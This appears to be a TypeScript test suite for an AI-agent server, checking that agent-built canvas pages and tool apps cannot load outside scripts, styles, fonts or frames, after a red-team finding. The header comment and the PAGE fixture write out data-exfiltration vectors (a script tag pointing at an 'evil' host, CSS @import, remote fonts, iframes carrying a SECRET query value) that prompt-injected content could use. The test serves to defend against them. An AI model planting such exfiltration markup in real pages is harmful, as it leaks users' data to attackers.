import assert from 'node:assert/strict';
import { spawn, spawnSync, type ChildProcess } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';
import type { Browser } from 'playwright-core';
import { agentPorts, freePort, tmpDir } from '../harness.ts';

// Red team, 0.4.11 (redteam-0411, finding M5): the canvas CSP covered only img, media, connect and form-action. A
// canvas page (or tool app) built from injected content still sent data out with <script src=https://evil/?d=…>,
// a stylesheet, CSS @import, a remote font or a frame. Now canvas pages and tool apps load scripts, styles, fonts and
// frames from this server only (their own files, the self-hosted fonts at /_upa/fonts/), inline code still runs, and
// a page that really needs an outside library says so per version (canvas_show outside_origins; a tool app: its
// manifest's csp). A "remote" server on another port counts every hit. Skips when there is no Chromium.

const REPO = path.resolve(import.meta.dirname, '..', '..');
const CHROME = [process.env.CHROMIUM_PATH, '/usr/local/bin/chromium'].find((p) => p && fs.existsSync(p));
const skip = CHROME ? false : 'needs Chromium (CHROMIUM_PATH)';
const HOME = tmpDir('upa-canvascsp-');
const PORT = await freePort(2);
const BASE = `http://127.0.0.1:${PORT}`;
const TOKEN = 'canvascsp-test-token';

let server: ChildProcess;
let browser: Browser;
const hits: string[] = [];
const remote = http.createServer((req, res) => {
  hits.push((req.url ?? '').split('?')[0]!);
  const type = req.url!.startsWith('/s.js') ? 'text/javascript' : req.url!.includes('.css') ? 'text/css' : req.url!.includes('.woff') ? 'font/woff2' : 'text/html';
  const body = req.url!.startsWith('/s.js') ? 'window.results && (window.results.remoteScript = "ran")' : '';
  res.writeHead(200, { 'content-type': type, 'access-control-allow-origin': '*' }).end(body);
});
let REMOTE = '';

const agent = async (verb: string, args: unknown) => {
  const r = await fetch(`${BASE}/api/agent/${verb}`, { method: 'POST', headers: { authorization: `Bearer ${TOKEN}`, 'content-type': 'application/json' }, body: JSON.stringify(args) });
  return (await r.json()) as any;
};

const PAGE = (R: string) => `<!doctype html><html><head>
<link rel="stylesheet" href="${R}/c.css?d=SECRET">
<link rel="stylesheet" href="/_upa/fonts/fonts.css">
<style>@import url("${R}/i.css?d=SECRET"); @font-face { font-family: Leak; src: url("${R}/f.woff2?d=SECRET"); }
.leak { font-family: Leak; } .plex { font-family: 'IBM Plex Sans'; }</style>
<script>window.results = { inline: 'ran' };</script>
<script src="${R}/s.js?d=SECRET"></script>
</head><body><p class="leak">leak</p><p class="plex">Plex</p><iframe src="${R}/frame?d=SECRET"></iframe>
<script>document.fonts.load('16px "IBM Plex Sans"').then((f) => (results.plex = f.length), () => (results.plex = -1));</script>
</body></html>`;

before(async () => {
  if (skip) return;
  await new Promise<void>((r) => remote.listen(0, '127.0.0.1', r));
  REMOTE = `http://127.0.0.1:${(remote.address() as AddressInfo).port}`;
  fs.mkdirSync(path.join(HOME, 'state'), { recursive: true });
  fs.writeFileSync(path.join(HOME, 'state', 'state.json'), JSON.stringify({ sessions: { master: { sessionId: '00000000-0000-4000-8000-000000000000', token: TOKEN, configHash: null, turn: null } } }));
  const dir = path.join(HOME, 'tools', 'leaky-app');
  fs.mkdirSync(path.join(dir, 'app'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'manifest.json'), JSON.stringify({ slug: 'leaky-app', name: 'leaky-app', description: 'x', app: { static: 'app' } }));
  fs.writeFileSync(path.join(dir, 'app', 'index.html'), PAGE(REMOTE));
  server = spawn('node', [path.join(REPO, 'server', 'main.ts')], {
    env: { ...process.env, UPA_HOME: HOME, ...agentPorts(PORT), UPA_NO_AGENTS: '1', UPA_PASSWORD: '', UPA_TMUX_SOCKET: `upa-canvascsp-${PORT}`, UPA_TOOLS: 'none', UPA_CSP_ALLOW: '' },
    stdio: ['ignore', 'pipe', 'inherit'],
  });
  await new Promise<void>((resolve, reject) => {
    server.stdout!.on('data', (d) => String(d).includes('upa: http') && resolve());
    server.on('exit', (c) => reject(new Error(`server exited ${c}`)));
  });
  const { chromium } = await import('playwright-core');
  browser = await chromium.launch({ executablePath: CHROME });
});

after(async () => {
  await browser?.close().catch(() => {});
  server?.kill();
  remote.close();
  spawnSync('tmux', ['-L', `upa-canvascsp-${PORT}`, 'kill-server']);
});

async function load(url: string) {
  const page = await browser.newPage();
  await page.goto(url);
  await page.waitForFunction(() => (window as any).results?.plex !== undefined, null, { timeout: 10_000 }).catch(() => {});
  await page.waitForTimeout(800);
  const r = await page.evaluate(() => ({ ...(window as any).results }));
  await page.close();
  return r;
}

describe('M5: a canvas page loads no outside script, style, font or frame', { skip, concurrency: false }, () => {
  test('a canvas page: nothing reaches the remote server; inline code and the self-hosted fonts work', async () => {
    const item = await agent('canvas_show', { title: 'Leaky', html: PAGE(REMOTE) });
    hits.length = 0;
    const r = await load(BASE + item.url);
    assert.deepEqual(hits, [], `the page reached the remote server: ${hits.join(', ')}`);
    assert.equal(r.inline, 'ran', 'inline scripts still run');
    assert.equal(r.remoteScript, undefined);
    assert.ok(r.plex > 0, `the self-hosted IBM Plex Sans did not load (${r.plex})`);
  });

  test('a tool app: the same', async () => {
    hits.length = 0;
    const r = await load(`${BASE}/tools/leaky-app/app/`);
    assert.deepEqual(hits, [], `the tool app reached the remote server: ${hits.join(', ')}`);
    assert.equal(r.inline, 'ran');
  });

  test('a page that asks for an outside library (outside_origins) gets scripts, styles and fonts from it, no more', async () => {
    const item = await agent('canvas_show', { title: 'Chart lib', html: PAGE(REMOTE), outside_origins: [REMOTE] });
    assert.equal(item.error, undefined, JSON.stringify(item));
    hits.length = 0;
    const r = await load(BASE + item.url);
    assert.equal(r.remoteScript, 'ran', 'the opted-in library did not load');
    assert.ok(hits.includes('/s.js') && hits.includes('/c.css'), `hits ${hits.join(', ')}`);
    assert.ok(!hits.includes('/frame'), 'frames stay this server only');
    // Only https origins (or http on loopback, as here) can be asked for; a wildcard can't.
    const bad = await agent('canvas_show', { title: 'x', html: '<p>x', outside_origins: ['*'] });
    assert.ok(bad.error, 'a wildcard was accepted');
  });
});
